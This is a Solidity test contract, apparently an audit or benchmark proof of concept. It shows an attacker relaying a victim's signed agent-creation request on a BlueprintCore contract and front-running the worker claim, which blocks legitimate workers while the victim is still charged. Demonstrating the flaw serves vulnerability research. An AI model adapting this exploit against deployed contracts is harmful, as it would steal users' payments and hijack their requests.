// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L04_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xA77AC);
        address legitWorker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment(victim);

        // Before attack: a fresh signed request is claimable by a legitimate worker.
        bytes32 project1 = bytes32(uint256(1));
        bytes32 request1 = _createSignedRequest(attacker, project1, "proposal-one");

        vm.startPrank(legitWorker);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (project1, request1))
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker should claim before attack");

        // Attack: attacker relays a signed request and immediately claims it as a worker.
        bytes32 project2 = bytes32(uint256(2));
        bytes32 request2 = _createSignedRequest(attacker, project2, "proposal-two");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(project2, request2);

        // After attack: a fresh legitimate worker cannot claim the same request.
        vm.startPrank(legitWorker);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (project2, request2))
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker must be blocked after attacker claim");

        // Victim paid for both signed agent creations, including the captured one.
        assertEq(mockToken.balanceOf(victim), 800e18, "victim paid for captured request");
    }

    function _setupPayment(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createSignedRequest(address attacker, bytes32 projectId, string memory proposal)
        private
        returns (bytes32 requestID)
    {
        string memory serverURL = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.startPrank(attacker);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId,
            proposal,
            address(0),
            serverURL,
            address(mockToken),
            sig
        );
        vm.stopPrank();
    }
}
